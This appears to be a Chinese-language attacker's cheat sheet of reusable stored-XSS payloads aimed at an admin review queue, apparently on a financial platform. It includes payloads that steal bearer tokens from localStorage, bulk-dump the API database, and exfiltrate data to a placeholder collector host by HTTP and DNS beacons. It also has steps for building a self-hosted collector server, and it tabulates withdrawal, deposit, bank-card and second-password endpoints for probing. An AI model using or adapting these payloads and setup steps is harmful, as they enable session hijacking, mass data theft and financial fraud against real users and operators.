# Review-queue 载荷与信标：可直接复用的片段

## 1. 三种载荷变体（按渲染上下文选）

### A. 同源拉库（首选，一次触发 = 全库）
```html
<img src=x onerror="(async()=>{try{let t=localStorage['<token_key>']||localStorage.getItem('<token_key>');for(let p=1;p<=60;p++){let r=await fetch('/api/<list>',{method:'POST',headers:{'Content-Type':'application/json','Authorization':'Bearer '+t},body:JSON.stringify({page:p,page_size:5000})});let d=await r.text();if(d&&d.length>50){await fetch('https://<collector>/ul?p='+p,{method:'POST',body:d});}}}catch(e){}})()">
```

### B. 纯 token 外带
```html
<img src=x onerror="new Image().src='https://<collector>/tk?d='+encodeURIComponent(localStorage['<token_key>']||JSON.stringify(localStorage))">
```

### C. DNS 分片（CSP/混合内容拦截时的兜底）
```html
<svg onload="var b=btoa(localStorage['<token_key>']||'').replace(/[^a-zA-Z0-9]/g,'');var i=0;(function f(){if(i*40<b.length){new Image().src='http://x'+i+'-'+b.slice(i*40,(i+1)*40)+'.<dnslog-domain>';i++;setTimeout(f,300)}})()">
```

### 属性注入（图片 URL 字段被插进 `src="..."` 时）
```
x" onerror="location='https://<collector>/x?t='+encodeURIComponent(localStorage['<token_key>'])
```

## 2. 自建信标（CN 可达）

```bash
# 1) 证书：sslip.io 把 <public_ip>.sslip.io 解析到该 IP，Let's Encrypt 可签
certbot certonly --webroot -w /var/www/html -d <public_ip>.sslip.io \
  --non-interactive --agree-tos --register-unsafely-without-email
# certbot 的 nginx 插件可能未装；用 webroot/standalone，不要退回自签

# 2) nginx vhost：443 ssl -> 127.0.0.1:8899（client_max_body_size 50m）
# 3) collector：记录 method/path/headers/body 到 xss_hits.log，返回 1x1 GIF
# 4) 自测
curl -sSk "https://<public_ip>.sslip.io/selftest" -d 'hello=1'
tail -1 xss_hits.log   # 必须看到记录，再投载荷
```

- 上线后会被互联网扫描器扫（`/prod/.env`、`/.git/config` 一类噪声），**按路径过滤**（`/ul`、`/tk`、`/pub`）找真命中，不要把噪声当回连。

## 3. 通道可达性阶梯（先探再投）

| 接口 | 探测方式 | 开/关判据 |
|---|---|---|
| 提现 | `withdraw/create {number, address_id, second_password, coin:<资产码>}` | `提现维护中`/`资金统筹期` = 关；`单笔最小N`/`系统繁忙` = 该通道在业务层，继续 |
| 充值 | `deposit2/create {number, name, pay_type}` | `无可用支付方式` = 全关 |
| 收款卡 | `bankcard/create {real_name, bank_name, open_bank, card_num}` | `创建成功` = 自由文本字段可用（open_bank 实测可写 200 字） |
| 二密 | `account/update {second_password}` | `更新成功` = 无旧密直接设置 |

## 4. 队列状态枚举探测

1. `create` 先空 body 读校验器，按报错顺序补字段（`type` → `status` → content/title/...）。
2. `status` 逐个值试：合法值推进，非法值回「状态值字段值不合法」。
3. 终态（常见 4/5）可能要求补充材料（如 `请上传媒体文件`）且**改入后不可回退**（`当前状态不可编辑`）——终态不要批量用。
4. 待审值（常见 3）才是审核队列的入口；投完回读 `info` 确认 `status` 未变。
